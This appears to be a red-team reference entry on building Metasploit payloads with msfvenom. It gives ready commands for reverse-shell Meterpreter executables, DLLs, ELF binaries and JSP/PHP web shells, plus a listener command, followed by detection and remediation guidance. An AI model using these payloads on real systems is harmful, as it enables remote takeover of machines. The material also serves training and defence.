---
id: COMM-PAYLOAD-GENERATION-WITH-MSFVENOM
title: "Payload Generation with msfvenom"
category: command-and-control
attack: ["T1587.001", "T1059", "T1105"]
platforms: ["windows", "linux", "macos", "web"]
tags: ["msfvenom", "metasploit", "meterpreter", "payload"]
tools: ["msfvenom", "metasploit"]
risk: high
---
# Payload Generation with msfvenom

> **ATT&CK:** T1587.001, T1059, T1105 · **Category:** Command & Control · **Platforms:** windows, linux, macos, web · **OPSEC risk:** high

## Overview

msfvenom is Metasploit's standalone payload generator, combining payload selection, encoding, and output formatting to produce executables, shellcode, DLLs, and web shells that call back to a Metasploit handler. On engagements it is the fastest way to generate a reverse shell or staged/stageless Meterpreter for a quick C2 session, CTF, or proof-of-concept. Because default output is heavily signatured, it is best for labs, training, and permissive environments; serious red-team ops generate implants from a dedicated C2 framework instead.

## Commands

```bash
# Enumerate available payloads and output formats for the target OS.
msfvenom --list payloads | grep -i <OS>
msfvenom --list formats
# Staged Windows x64 Meterpreter reverse TCP as an EXE.
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o payload.exe
# Stageless (underscore) HTTPS Meterpreter as a DLL for TLS-wrapped C2.
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=<LHOST> LPORT=443 -f dll -o payload.dll
# Linux x64 ELF reverse-TCP Meterpreter.
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o payload.elf
# Raw shellcode in C format with bad characters removed (exploit-dev use case).
msfvenom -p windows/x64/exec CMD=calc.exe -b '\x00\x0a\x0d' -f c
# Web payloads (JSP/PHP) for exploitable upload/deploy functionality.
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.jsp
msfvenom -p php/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.php
# Catch the callback with a matching multi/handler (payload must match exactly, including the stageless underscore).
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter_reverse_https; set LHOST <LHOST>; set LPORT 443; set ExitOnSession false; exploit -j"
```

## Detection & OPSEC

Default msfvenom output is among the most-signatured code in existence and is caught by virtually all AV/EDR statically on write and dynamically on execution; built-in encoders like x86/shikata_ga_nai are themselves signatured and do not defeat modern defenses. Script formats (PHP/JSP/PowerShell) trigger AMSI. At runtime, staged payloads first pull the stage over the network (reverse_tcp stagers are cleartext; reverse_https wraps in TLS), visible in Zeek/proxy logs. Meterpreter performs reflective DLL injection and migration, generating Sysmon Event ID 8 (CreateRemoteThread) and 10 (ProcessAccess), plus Event ID 1/3 and Windows 4688 process creation with unusual parent/child chains from unsigned binaries. Web-shell payloads leave anomalous JSP/PHP files in web roots with recent timestamps and attacker-controlled names.

## Remediation

Deploy EDR/NGAV with behavioral and in-memory detection, keep AMSI enabled, and enforce application allowlisting (WDAC/AppLocker) plus Microsoft Attack Surface Reduction rules to block execution from temp/download directories. Monitor Sysmon for cross-process CreateRemoteThread/ProcessAccess and anomalous parents (e.g., Office or a browser spawning rundll32/powershell). Control egress through an authenticated proxy and inspect TLS to catch staged stager downloads and HTTPS callbacks. On servers, restrict file-upload handlers, validate content types, and disable dangerous interpreters (PHP/JSP) in writable upload paths, and run periodic YARA memory scans for Meterpreter artifacts. File-integrity monitoring on web roots flags newly written script files.

## References

- https://attack.mitre.org/techniques/T1587/001/
- https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html
- https://book.hacktricks.xyz/generic-methodologies-and-resources/reverse-shells/msfvenom

